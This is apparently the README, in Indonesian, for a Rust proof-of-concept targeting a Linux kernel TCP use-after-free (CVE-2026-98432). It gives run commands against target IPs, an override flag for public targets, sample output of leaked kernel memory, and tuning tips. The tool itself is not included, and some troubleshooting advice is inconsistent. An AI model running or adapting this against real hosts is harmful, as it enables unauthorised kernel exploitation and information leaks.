# poc_cve_2026_98432

**Proof of Concept (PoC) untuk CVE-2026-98432** — kerentanan *use-after-free* di kernel Linux TCP/IP stack.

> ⚠️ Hanya untuk penelitian/educational di lingkungan lab yang sah. Jangan digunakan terhadap target yang tidak Anda miliki izin tertulis.

---

## 🚀 Cara menjalankan

```bash
# 1. Build release
cargo build --release

# 2. Jalankan (butuh root/Administrator)
# Windows: jalankan terminal sebagai Administrator
# Linux: sudo
./target/release/poc_cve_2026_98432 <target_ip>:<target_port> [--pcap <file>] [--allow-public]
```

**Contoh:**

```bash
# Target server di lab (private IP)
./target/release/poc_cve_2026_98432 192.168.1.100:80

# Dengan pcap output untuk analisis Wireshark
./target/release/poc_cve_2026_98432 192.168.1.100:80 --pcap capture.pcap

# Jika target bukan private IP (mis. public), perlu flag override
./target/release/poc_cve_2026_98432 203.0.113.5:80 --allow-public
```

---

## 📦 Parameter CLI

| Argumen | Keterangan |
|---|---|
| `<target>:<port>` | **Wajib.** IP dan port target (harus ada service TCP listener). |
| `--pcap <file>` | Optional. Simpan paket mentah ke file pcap untuk inspeksi Wireshark. |
| `--allow-public` | Optional. Izinkan target non-private (default: blokir untuk safety). |

---

## 📊 Output yang diharapkan

```
attempts: 1247 synacks: 1247 hits: 0
...
[!] UAF ORACLE HIT #3 at attempt sport=62103 (expected magic a1b2c3d4 tag 5a5a5a5a)
    tcp 192.168.1.100:80 -> 192.168.1.50:62103 seq=... ack=... flags=0x12
    SYN-ACK echoed magic a1b2c3d4 tag 5a5a5a5a, belongs to another allocation (expected deadbeef)
    ip options:
    0000  44 28 05 00 11 22 33 44 55 66 77 88 99 aa bb cc  D(...3DUfw....
    frame saved to capture.pcap (#12)
[+] use-after-free evidence observed on the target.
```

- **`hits > 0` / `leaks > 0`** → bukti *use-after-free* terdeteksi (kernel pointer bocor ke SYN-ACK).
- **`noopt` warning** → target pakai *syncookies*, strip IPv4 options, atau *SYN queue* penuh → coba turunkan rate atau beda port.

---

## ⚠️ Catatan keamanan

1. **Hanya gunakan di lab sendiri / target yang Anda miliki izin tertulis.**  
   Mengirim paket TCP *raw* (SYN, ACK, RST) bisa terdeteksi IDS/IPS.
2. Target harus **Linux dengan kernel rentan** (belum dipatch).
3. Target harus ada **service TCP** yang mendengarkan (HTTP, SSH, dll).
4. Latency rendah (LAN / VM lokal) lebih baik — *race condition* ini sensitif terhadap timing.

---

## 🛠 Troubleshoot

| Masalah | Solusi |
|---|---|
| `raw socket setup failed (need root/CAP_NET_RAW)` | Jalankan terminal sebagai **Administrator** (Windows) atau `sudo` (Linux). |
| `no SYN-ACK received` | Kurangi `spray_rate`, coba port lain, atau pastikan target tidak pakai *syncookies*. |
| `noopt` warning terus muncul | Target *strip IPv4 options* atau *syncookies* aktif. Coba `--allow-public` atau turunkan rate. |
| `LNK2019: unresolved external symbol sigaction` / `poll` | Sudah fix di build release — pastikan `cargo build --release`. |

---

Dibuat dengan ❤️ menggunakan Rust untuk tujuan penelitian keamanan.